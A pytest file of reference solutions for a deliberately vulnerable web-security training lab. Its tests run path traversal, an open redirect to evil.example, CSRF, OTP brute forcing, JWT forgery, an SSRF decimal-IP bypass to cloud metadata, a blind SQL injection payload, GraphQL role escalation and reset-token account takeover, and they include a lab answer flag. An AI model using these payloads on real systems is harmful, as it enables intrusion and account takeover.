"""
Reference solutions for wave-5 labs (client-side, auth and business logic).

Skipped unless VULNLAB_URL points at a running instance:
    VULNLAB_URL=http://127.0.0.1:8080 pytest tests/test_integration_wave5.py
"""
from __future__ import annotations

import base64
import os

import httpx
import jwt as pyjwt
import pytest

from app.core.config import settings

BASE = os.getenv("VULNLAB_URL")
pytestmark = pytest.mark.skipif(not BASE, reason="set VULNLAB_URL to run e2e")


def _api():
    return httpx.Client(base_url=BASE, timeout=15)


def test_path_traversal_reads_secret():
    with _api() as c:
        c.post("/api/labs/path-traversal-invoice/reset")
        r = c.get("/lab/path-traversal-invoice/download", params={"file": "../traversal_secret"})
        assert r.status_code == 200
        assert "PATH-TRAVERSAL-SECRET" in r.json()["content"]
        assert c.get("/api/labs/path-traversal-invoice/status").json()["solved"] is True


def test_open_redirect_to_attacker_host():
    with _api() as c:
        c.post("/api/labs/open-redirect-sso/reset")
        r = c.get(
            "/lab/open-redirect-sso/login",
            params={"next": "https://evil.example/phish"},
            follow_redirects=False,
        )
        assert r.status_code == 302
        assert "evil.example" in r.headers["location"]
        assert c.get("/api/labs/open-redirect-sso/status").json()["solved"] is True


def test_csrf_email_change_without_token():
    with _api() as c:
        c.post("/api/labs/csrf-email-change/reset")
        assert c.get("/lab/csrf-email-change/login").status_code == 200
        r = c.post("/lab/csrf-email-change/change", data={"email": "pwned@evil.test"})
        assert r.status_code == 200
        assert r.json()["csrf_protected"] is False
        assert c.get("/api/labs/csrf-email-change/status").json()["solved"] is True
        c.post("/api/labs/csrf-email-change/reset")


def test_clickjacking_widget_has_no_framing_protection():
    with _api() as c:
        c.post("/api/labs/clickjacking-frame/reset")
        r = c.get("/lab/clickjacking-frame/widget", headers={"Sec-Fetch-Dest": "iframe"})
        assert r.status_code == 200
        assert "x-frame-options" not in {k.lower() for k in r.headers}
        assert c.get("/api/labs/clickjacking-frame/status").json()["solved"] is True


def test_otp_bruteforce_all_900_codes():
    with _api() as c:
        c.post("/api/labs/otp-bruteforce/reset")
        assert c.post("/lab/otp-bruteforce/request").json()["sent"] is True
        hit = False
        for code in range(100, 1000):
            r = c.post("/lab/otp-bruteforce/verify", json={"code": str(code)})
            if r.status_code == 200 and r.json().get("ok"):
                hit = True
                break
        assert hit
        assert c.get("/api/labs/otp-bruteforce/status").json()["solved"] is True


def test_jwt_weak_secret_forge_admin():
    with _api() as c:
        c.post("/api/labs/jwt-weak-secret/reset")
        token = pyjwt.encode(
            {"sub": "attacker", "role": "admin"},
            settings.JWT_SECRET,
            algorithm="HS256",
        )
        r = c.get(
            "/lab/jwt-weak-secret/admin",
            headers={"Authorization": f"Bearer {token}"},
        )
        assert "flag" in r.json()
        assert c.get("/api/labs/jwt-weak-secret/status").json()["solved"] is True


def test_api_version_bypass_legacy_route():
    with _api() as c:
        c.post("/api/labs/api-version-bypass/reset")
        assert c.get("/lab/api-version-bypass/v1/users").status_code in (401, 403)
        r = c.get("/lab/api-version-bypass/v2/users")
        assert r.status_code == 200
        assert r.json()["users"]
        assert c.get("/api/labs/api-version-bypass/status").json()["solved"] is True


def test_price_manipulation_underpays():
    with _api() as c:
        c.post("/api/labs/price-manipulation-checkout/reset")
        r = c.post(
            "/lab/price-manipulation-checkout/checkout",
            json={"product_id": 1, "quantity": 1, "unit_price_cents": 1},
        )
        assert r.status_code == 200
        assert r.json()["underpaid"] is True
        assert c.get("/api/labs/price-manipulation-checkout/status").json()["solved"] is True


def test_ssrf_blocklist_bypass_decimal_ip():
    with _api() as c:
        c.post("/api/labs/ssrf-filter-bypass/reset")
        r = c.post(
            "/lab/ssrf-filter-bypass/fetch",
            json={"url": "http://2852039166/latest/meta-data/"},
        )
        assert r.status_code == 200
        assert "ami-id" in r.json()["body"]
        assert c.get("/api/labs/ssrf-filter-bypass/status").json()["solved"] is True


def test_graphql_mutation_promotes_user():
    with _api() as c:
        c.post("/api/labs/graphql-mutation-authz/reset")
        query = 'mutation { updateRole(id: 2, role: "admin") { id username role } }'
        r = c.post("/lab/graphql-mutation-authz/graphql", json={"query": query})
        assert r.status_code == 200
        assert r.json()["data"]["updateRole"]["role"] == "admin"
        assert c.get("/api/labs/graphql-mutation-authz/status").json()["solved"] is True
        c.post("/api/labs/graphql-mutation-authz/reset")


def test_blind_sqli_boolean_oracle_and_submit():
    with _api() as c:
        c.post("/api/labs/blind-sqli-extraction/reset")
        payload = "' OR (SELECT substr(secret,1,1) FROM lab_secrets LIMIT 1)='F'--"
        r = c.get("/lab/blind-sqli-extraction/check", params={"username": payload})
        assert r.json()["exists"] is True
        r = c.post(
            "/lab/blind-sqli-extraction/submit",
            json={"flag": "FLAG{blind_oracle_extracted_bit_by_bit}"},
        )
        assert r.json()["correct"] is True
        assert c.get("/api/labs/blind-sqli-extraction/status").json()["solved"] is True


def test_weak_reset_token_takeover():
    with _api() as c:
        c.post("/api/labs/weak-reset-token/reset")
        token = base64.urlsafe_b64encode(b"reset:admin").decode()
        r = c.post(
            "/lab/weak-reset-token/reset",
            json={"username": "admin", "token": token, "new_password": "Hacked-Pass-123"},
        )
        assert r.status_code == 200
        assert r.json()["reset"] is True
        assert c.get("/api/labs/weak-reset-token/status").json()["solved"] is True
        # Restore the seeded admin password for the rest of the suite.
        c.post("/api/labs/weak-reset-token/reset")
